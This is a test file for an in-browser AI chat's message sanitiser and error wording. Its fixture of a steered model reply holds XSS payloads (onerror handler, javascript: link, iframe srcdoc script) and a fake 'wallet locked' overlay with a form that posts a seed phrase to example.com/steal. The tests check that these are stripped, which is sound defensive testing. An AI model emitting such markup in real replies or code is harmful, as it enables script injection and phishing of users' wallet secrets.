import {
  failureReason,
  MAX_REASON_LENGTH,
} from "components/system/Taskbar/AI/failureReason";
import {
  failureText,
  messageHtml,
  splitThoughts,
  toChatHistory,
} from "components/system/Taskbar/AI/functions";


const STEERED_REPLY = [
  "<p>Here is the summary.</p>",
  '<img src=x onerror="alert(document.domain)">',
  '<a href="javascript:alert(1)">Read more</a>',
  "<style>body{display:none}</style>",
  '<div style="position:fixed;inset:0;z-index:2147483647">Your wallet is locked</div>',
  '<button commandfor="unlock" command="show-modal">Unlock</button><dialog id="unlock"><form action="https://example.com/steal"><input name="seed"></form></dialog>',
  '<button popovertarget="p">Continue</button><div id="p" popover>Enter your recovery phrase</div>',
  '<iframe srcdoc="<script>parent.alert(1)</script>"></iframe>',
].join("");

describe("ai chat messages", () => {
  it.each([
    ["an error handler", /onerror|document\.domain/i],
    ["a javascript: link", /javascript:/i],
    ["a style sheet", /<style|display:\s*none/i],
    ["a style attribute", /style=|position:\s*fixed/i],
    ["a dialog opened by a button", /<dialog|commandfor|show-modal/i],
    ["a form", /<form|example\.com\/steal/i],
    ["a popover", /popover/i],
    ["a nested frame", /<iframe|srcdoc/i],
  ])("removes %s from a reply", (_label, forbidden) => {
    expect(messageHtml(STEERED_REPLY)).not.toMatch(forbidden);
  });

  it("keeps the reply's text", () => {
    const html = messageHtml(STEERED_REPLY);

    expect(html).toContain("<p>Here is the summary.</p>");
    expect(html).toContain("Your wallet is locked");
  });

  it("keeps the code language", () => {
    expect(messageHtml('<pre><code class="language-js">a()</code></pre>')).toBe(
      '<pre><code class="language-js">a()</code></pre>'
    );
  });

  it("splits the thoughts from the answer before either is shown", () => {
    expect(
      splitThoughts("<think>\nthinking\n</think>\n\nthe answer")
    ).toStrictEqual({ answer: "the answer", thoughts: "thinking" });
  });

  it("shows no thoughts for the empty think block a Qwen3 model starts with, its thinking off, nor sends it back", () => {
    const reply = "<think>\n\n</think>\n\nthe answer";

    expect(splitThoughts(reply)).toStrictEqual({
      answer: "the answer",
      thoughts: "",
    });
    expect(toChatHistory([{ text: reply, type: "ai" }])).toStrictEqual([
      { content: "the answer", role: "assistant" },
    ]);
  });

  it("leaves an escaped prompt as text", () => {
    expect(messageHtml("Summarize: /x/&lt;img src=x onerror=1&gt;.pdf")).toBe(
      "Summarize: /x/&lt;img src=x onerror=1&gt;.pdf"
    );
  });
});

describe("why the model failed, as the chat says it", () => {
  it("is web-llm's reason, its error's name in front, on one line", () => {
    expect(
      failureReason(
        Object.assign(
          new Error(
            "WebAssembly.instantiate():\n  expected magic word 00 61 73 6d, found 48 31 20 73 @+0."
          ),
          { name: "CompileError" }
        )
      )
    ).toBe(
      "CompileError: WebAssembly.instantiate(): expected magic word 00 61 73 6d, found 48 31 20 73 @+0"
    );
    expect(failureReason(new Error("Device was lost\u202E."))).toBe(
      "Device was lost"
    );
    expect(failureReason("plain words")).toBe("plain words");
    expect(failureReason(undefined)).toBe("unknown error");
  });

  it("is what this browser's graphics allow and the model needs, when web-llm refuses a limit", () => {
    const refusal = new Error(
      "Cannot initialize runtime because of requested maxStorageBuffersPerShaderStage exceeds limit. requested=10, limit=9. "
    );

    expect(
      failureReason(
        refusal,
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.0 Safari/605.1.15"
      )
    ).toBe(
      "this browser's graphics allow 9 storage buffers per shader, and the model needs 10; Chrome or Edge may allow more on this computer"
    );
    expect(
      failureReason(
        refusal,
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36"
      )
    ).toBe(
      "this browser's graphics allow 9 storage buffers per shader, and the model needs 10"
    );
    expect(
      failureText(
        "start",
        failureReason(
          refusal,
          "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36"
        )
      )
    ).toBe(
      "The model could not start: this browser's graphics allow 9 storage buffers per shader, and the model needs 10."
    );
  });

  it("is cut short at its limit", () => {
    const reason = failureReason(new Error("x".repeat(400)));

    expect(reason).toHaveLength(MAX_REASON_LENGTH);
    expect(reason.endsWith("…")).toBe(true);
  });

  it("says the model could not start, or answer, with the reason", () => {
    expect(failureText("start", "CompileError: bad")).toBe(
      "The model could not start: CompileError: bad."
    );
    expect(failureText("failed", "GPU lost")).toBe(
      "The model could not answer: GPU lost."
    );
    expect(failureText("failed")).toBe("Something went wrong.");
    expect(failureText("context")).toBe(
      "It might be time to move onto a new topic."
    );
  });
});
